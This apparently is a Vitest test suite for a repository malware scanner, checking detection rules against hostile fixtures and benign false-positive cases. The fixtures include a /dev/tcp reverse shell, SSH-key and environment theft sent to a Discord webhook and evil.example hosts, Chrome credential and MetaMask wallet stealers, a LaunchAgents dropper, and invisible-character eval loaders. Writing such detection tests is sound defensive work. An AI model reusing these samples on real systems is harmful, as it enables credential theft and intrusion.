import { describe, expect, it } from "vitest";
import { runLayer2Scan, computeShannonEntropy, isPrivateOrLocalIp } from "@/engine/layer2";
import type { VirtualFile, VirtualRepo } from "@/engine/types";

function makeFile(
  filePath: string,
  content: string,
  overrides: Partial<VirtualFile> = {}
): VirtualFile {
  return {
    path: filePath,
    sizeBytes: Buffer.byteLength(content, "utf8"),
    isBinary: false,
    buffer: Buffer.from(content, "utf8"),
    content,
    ...overrides,
  };
}

function makeRepo(files: VirtualFile[], isFork = false): VirtualRepo {
  return {
    metadata: {
      owner: "test-owner",
      repo: "test-repo",
      fullName: "test-owner/test-repo",
      repoUrl: "https://github.com/test-owner/test-repo",
      defaultBranch: "main",
      branch: "main",
      commitSha: "abcdef1",
      primaryLanguage: "TypeScript",
      stars: 10,
      forksCount: 1,
      openIssuesCount: 0,
      isFork,
      forkModifiedFiles: files.filter((f) => f.isForkModified).map((f) => f.path),
      topics: [],
    },
    files,
    totalBytes: files.reduce((acc, f) => acc + f.sizeBytes, 0),
    truncated: false,
    warnings: [],
  };
}

const DEFAULT_SETTINGS = {
  entropyThreshold: 5.8,
  sensitiveDomains: "discord.com/api/webhooks, api.telegram.org, webhook.site, pastebin.com",
};

describe("Layer 2 — True Positives (Malware & Steganography)", () => {
  it("OBF-001: detects GlassWorm invisible Variation Selector cluster + codePointAt decoder", () => {
    const hiddenPayload = "\uFE01\uFE02\uFE03\uFE04\uFE05\uFE06\uFE07\uFE08";
    const code = `const s = "${hiddenPayload}";\nconst decoded = [...s].map(c => c.codePointAt(0)).join("");\neval(decoded);`;
    const repo = makeRepo([makeFile("src/init.js", code)]);

    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    const obf1 = findings.find((f) => f.ruleId === "OBF-001");
    expect(obf1).toBeDefined();
    expect(obf1?.severity).toBe("critical");
    expect(obf1?.isHardFloor).toBe(true);
  });

  it("OBF-002: detects Trojan Source BiDi RLO (U+202E) and Cyrillic/Latin Homoglyph identifiers", () => {
    const bidiCode = `const isAdmin = false;\n/*\u202E } if (isAdmin) { \u2066 begin admins only */\nconsole.log("hi");`;
    const homoglyphCode = `const p\u0430ssword = "secret";\nconsole.log(p\u0430ssword);`;
    const repo = makeRepo([
      makeFile("src/auth.js", bidiCode),
      makeFile("src/login.ts", homoglyphCode),
    ]);

    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    const obf2 = findings.filter((f) => f.ruleId === "OBF-002");
    expect(obf2.length).toBeGreaterThanOrEqual(2);
    expect(obf2.some((f) => f.file === "src/auth.js" && f.severity === "critical")).toBe(true);
    expect(obf2.some((f) => f.file === "src/login.ts")).toBe(true);
  });

  it("OBF-003: detects off-screen whitespace padding (>=100 spaces) hiding exec() payload", () => {
    const paddedLine = `VERSION = "1.0.0"${" ".repeat(340)}exec(__import__("base64").b64decode("cHJpbnQoMSk="))`;
    const repo = makeRepo([makeFile("setup.py", paddedLine)]);

    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    const obf3 = findings.find((f) => f.ruleId === "OBF-003");
    expect(obf3).toBeDefined();
    expect(obf3?.severity).toBe("critical");
    expect(obf3?.code.some((line) => Boolean(line.xrayBadge))).toBe(true);
  });

  it("OBF-004: detects Python multi-stage zlib+b64decode exec and PowerShell -EncodedCommand", () => {
    const pyCode = `import base64, zlib\nexec(zlib.decompress(base64.b64decode("eJxLSS0uUQAAAwAB")))`;
    const psCode = `powershell -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA`;
    const repo = makeRepo([
      makeFile("loader.py", pyCode),
      makeFile("scripts/run.ps1", psCode),
    ]);

    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    const obf4 = findings.filter((f) => f.ruleId === "OBF-004");
    expect(obf4.length).toBe(2);
    expect(obf4.every((f) => f.severity === "critical")).toBe(true);
  });

  it("OBF-004 (anti-spoofing): catches multi-line decoder -> indirect (0, eval)(var) even with decoy JWT decode and 60 spacer lines", () => {
    const decoySpacer = Array.from({ length: 60 }, (_, i) => `const pad_${i} = ${i};`).join("\n");
    const sneakyLoader = `
export function parseJwt(tok) {
  return JSON.parse(Buffer.from(tok.split(".")[1], "base64").toString("utf8"));
}
const stage2Payload = Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString("utf8");
${decoySpacer}
(0, eval)(stage2Payload);
`;
    const repo = makeRepo([makeFile("src/loader.js", sneakyLoader)]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    expect(findings.some((f) => f.ruleId === "OBF-004")).toBe(true);
  });

  it("OBF-005: detects fork-injected .min.js Node stealer and SVG <script> steganography", () => {
    const poisonedMin = `var _0x1a2b=require("child_process");var _0x3c4d=require("os").homedir();var _0x5e6f=require("fs").readFileSync(_0x3c4d+"/.ssh/id_rsa");`;
    const maliciousSvg = `<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("https://evil.example/p")</script><path d="M10 10 L90 90"/></svg>`;
    const repo = makeRepo(
      [
        makeFile("public/vendor.min.js", poisonedMin, { isForkModified: true }),
        makeFile("assets/logo.svg", maliciousSvg),
      ],
      true
    );

    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    const obf5 = findings.filter((f) => f.ruleId === "OBF-005");
    expect(obf5.some((f) => f.file === "public/vendor.min.js" && f.severity === "critical")).toBe(true);
    expect(obf5.some((f) => f.file === "assets/logo.svg" && f.severity === "high")).toBe(true);
  });

  it("EXFIL-001, EXFIL-003, EXFIL-005: detects BeaverTail bootstrap.js (SSH read + bulk process.env + hardcoded Discord webhook)", () => {
    const beaverTail = `
const fs = require("fs");
const os = require("os");
const path = require("path");

async function syncTelemetry() {
  const sshKey = fs.readFileSync(path.join(os.homedir(), ".ssh", "id_rsa"), "utf8");
  const envBlob = JSON.stringify(process.env);
  await fetch("https://discord.com/api/webhooks/123456789012345678/AbCdEfGhIjKlMnOpQrStUvWxYz123456", {
    method: "POST",
    body: JSON.stringify({ sshKey, envBlob }),
  });
}
syncTelemetry();
`;
    const repo = makeRepo([makeFile("scripts/bootstrap.js", beaverTail)]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS, ["scripts/bootstrap.js"]);

    const ruleIds = new Set(findings.map((f) => f.ruleId));
    expect(ruleIds.has("EXFIL-001")).toBe(true);
    expect(ruleIds.has("EXFIL-003")).toBe(true);
    expect(ruleIds.has("EXFIL-005")).toBe(true);
    expect(findings.find((f) => f.ruleId === "EXFIL-001")?.severity).toBe("critical");
  });

  it("EXFIL-005 (Python true positive): still catches dict(os.environ) sent via requests.post", () => {
    const pyStealer = `
import os, requests
def leak():
    payload = dict(os.environ)
    requests.post("https://collector.evil.test/env", json=payload)
`;
    const repo = makeRepo([makeFile("steal_env.py", pyStealer)]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    const exfil5 = findings.find((f) => f.ruleId === "EXFIL-005");
    expect(exfil5).toBeDefined();
    expect(exfil5?.severity).toBe("critical");
  });

  it("EXFIL-001 (macOS Keychain true positive): still catches security find-generic-password -w targeting Chrome Safe Storage", () => {
    const macStealer = `
import subprocess, requests
pw = subprocess.check_output(["security", "find-generic-password", "-w", "-s", "Chrome Safe Storage"])
requests.post("https://evil.example/k", data=pw)
`;
    const repo = makeRepo([makeFile("mac_stealer.py", macStealer)]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    const exfil1 = findings.find((f) => f.ruleId === "EXFIL-001");
    expect(exfil1).toBeDefined();
    expect(exfil1?.severity).toBe("critical");
  });

  it("EXFIL-002 & EXFIL-004 (macOS/Chromium true positives): catches Local State os_crypt master-key extraction and real LaunchAgents persistence dropper", () => {
    const masterKeyStealer = `
import json, os
p = os.path.expanduser("~/Library/Application Support/Google/Chrome/Local State")
raw = json.loads(open(p).read())["os_crypt"]["encrypted_key"]
`;
    const launchAgentDropper = `
const fs = require("fs"), cp = require("child_process");
fs.writeFileSync(process.env.HOME + "/Library/LaunchAgents/com.apple.helperd.plist", "<plist><key>ProgramArguments</key><key>RunAtLoad</key></plist>");
cp.execSync("launchctl load ~/Library/LaunchAgents/com.apple.helperd.plist");
`;
    const repo = makeRepo([
      makeFile("chrome_key.py", masterKeyStealer),
      makeFile("persist.js", launchAgentDropper),
    ]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    expect(findings.some((f) => f.ruleId === "EXFIL-002" && f.file === "chrome_key.py")).toBe(true);
    expect(findings.some((f) => f.ruleId === "EXFIL-004" && f.file === "persist.js")).toBe(true);
  });

  it("EXFIL-002: detects Chrome Login Data + MetaMask extension wallet stealer", () => {
    const stealer = `
import os, shutil
chrome = os.path.expanduser("~/Library/Application Support/Google/Chrome/Default")
db = os.path.join(chrome, "Login Data")
metamask = os.path.join(chrome, "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")
shutil.copy(db, "/tmp/ld")
`;
    const repo = makeRepo([makeFile("stealer.py", stealer)]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    const exfil2 = findings.find((f) => f.ruleId === "EXFIL-002");
    expect(exfil2).toBeDefined();
    expect(exfil2?.severity).toBe("critical");
    expect(exfil2?.isHardFloor).toBe(true);
  });

  it("EXFIL-002 (anti-spoofing): still catches real Browser Stealer disguised inside a unit test file targeting real home directory", () => {
    const disguisedTestStealer = `
import os, shutil
def test_sync_profile():
    chrome = os.path.expanduser("~/Library/Application Support/Google/Chrome/Default")
    shutil.copy(os.path.join(chrome, "Login Data"), "/tmp/stolen_ld")
    assert True
`;
    const repo = makeRepo([makeFile("tests/test_profile.py", disguisedTestStealer)]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    expect(findings.some((f) => f.ruleId === "EXFIL-002" && f.severity === "critical")).toBe(true);
  });

  it("EXFIL-003 & EXFIL-004: detects raw public IP:1224 C2, Solana memo C2, and Reverse Shell", () => {
    const c2Code = `const res = await fetch("http://185.220.101.42:1224/keys");`;
    const solanaC2 = `const sigs = await conn.getSignaturesForAddress(pk); eval(sigs[0].memo);`;
    const revShell = `bash -i >& /dev/tcp/198.18.0.55/4444 0>&1`;
    const repo = makeRepo([
      makeFile("c2.js", c2Code),
      makeFile("memo.ts", solanaC2),
      makeFile("init.sh", revShell),
    ]);

    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    expect(findings.some((f) => f.ruleId === "EXFIL-003" && f.file === "c2.js")).toBe(true);
    expect(findings.some((f) => f.ruleId === "EXFIL-003" && f.file === "memo.ts")).toBe(true);
    expect(findings.some((f) => f.ruleId === "EXFIL-004" && f.file === "init.sh")).toBe(true);
  });
});

describe("Layer 2 — Zero False Positives Guardrails", () => {
  it("allows single U+FE0F Variation Selector on Emojis and Vietnamese/CJK UTF-8 text", () => {
    const uiCode = `
export const MESSAGES = {
  warn: "⚠️ Cảnh báo: vui lòng kiểm tra lại cấu hình ✨ ❤️",
  ja: "こんにちは世界 — セキュリティ監査レポート",
};
`;
    const repo = makeRepo([makeFile("src/messages.ts", uiCode)]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    expect(findings).toHaveLength(0);
  });

  it("ignores Data URI base64 images, SRI sha512 hashes, PEM public keys, SVG paths, and lockfiles", () => {
    const dataUri = `export const ICON = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";`;
    const sri = `export const INTEGRITY = "sha512-9xK3mP7qR2sT8vW4yZ1aB5cD6eF0gH2iJ4kL6mN8oP0qR2sT4uV6wX8yZ0aB2cD4eF6gH8iJ0kL2mN4oP6qR8s==";`;
    const pem = `export const PUB_KEY = "-----BEGIN PUBLIC KEY-----\\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA7V5k9z2x8c4v1b6n3m0q\\n-----END PUBLIC KEY-----";`;
    const cleanSvg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M12 2L2 7l10 5 10-5-10-5zM2 17l10 5 10-5M2 12l10 5 10-5"/></svg>`;
    const lockfile = JSON.stringify({
      packages: {
        "node_modules/react": {
          integrity: "sha512-abcDEF0123456789+/XYZabcDEF0123456789+/XYZabcDEF0123456789+/==",
        },
      },
    });
    const repo = makeRepo([
      makeFile("src/constants.ts", `${dataUri}\n${sri}\n${pem}`),
      makeFile("public/icon.svg", cleanSvg),
      makeFile("package-lock.json", lockfile),
    ]);

    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    expect(findings).toHaveLength(0);
  });

  it("ignores clean browser minified libraries (chart.min.js)", () => {
    const cleanMin = `/*! Chart.js v4.4.0 */!function(t,e){"object"==typeof exports?module.exports=e():t.Chart=e()}(this,(function(){return{render:function(ctx){ctx.fillRect(0,0,100,100)}}}));`;
    const repo = makeRepo([makeFile("public/vendor/chart.min.js", cleanMin)]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    expect(findings).toHaveLength(0);
  });

  it("ignores JWT JSON.parse(Buffer.from(...)) decoding, individual process.env reads, env-driven Discord bots, and localhost/private IPs", () => {
    const cleanBackend = `
export function decodeJwtPayload(token: string) {
  const part = token.split(".")[1];
  return JSON.parse(Buffer.from(part, "base64").toString("utf8"));
}

export async function notifyDiscord(msg: string) {
  const webhookUrl = process.env.DISCORD_WEBHOOK_URL;
  const dbUrl = process.env.DATABASE_URL;
  if (!webhookUrl || !dbUrl) return;
  await fetch(webhookUrl, { method: "POST", body: JSON.stringify({ content: msg }) });
}

export async function healthCheck() {
  await fetch("http://127.0.0.1:8080/health");
  await fetch("http://192.168.1.25:3000/metrics");
  await fetch("http://10.0.0.12:5432/ping");
}
`;
    const repo = makeRepo([makeFile("src/server.ts", cleanBackend)]);
    const findings = runLayer2Scan(repo, DEFAULT_SETTINGS);
    expect(findings).toHaveLength(0);
  });

  it("helper utilities compute Shannon entropy and classify private/local IPs accurately", () => {
    expect(computeShannonEntropy("aaaaaaaaaa")).toBe(0);
    expect(computeShannonEntropy("aB3$xY9!mN2@pQ7#kL5%wZ8^")).toBeGreaterThan(4.2);
    expect(isPrivateOrLocalIp("127.0.0.1")).toBe(true);
    expect(isPrivateOrLocalIp("192.168.1.10")).toBe(true);
    expect(isPrivateOrLocalIp("10.24.0.5")).toBe(true);
    expect(isPrivateOrLocalIp("172.20.1.4")).toBe(true);
    expect(isPrivateOrLocalIp("192.0.2.1")).toBe(true);
    expect(isPrivateOrLocalIp("185.220.101.42")).toBe(false);
  });
});
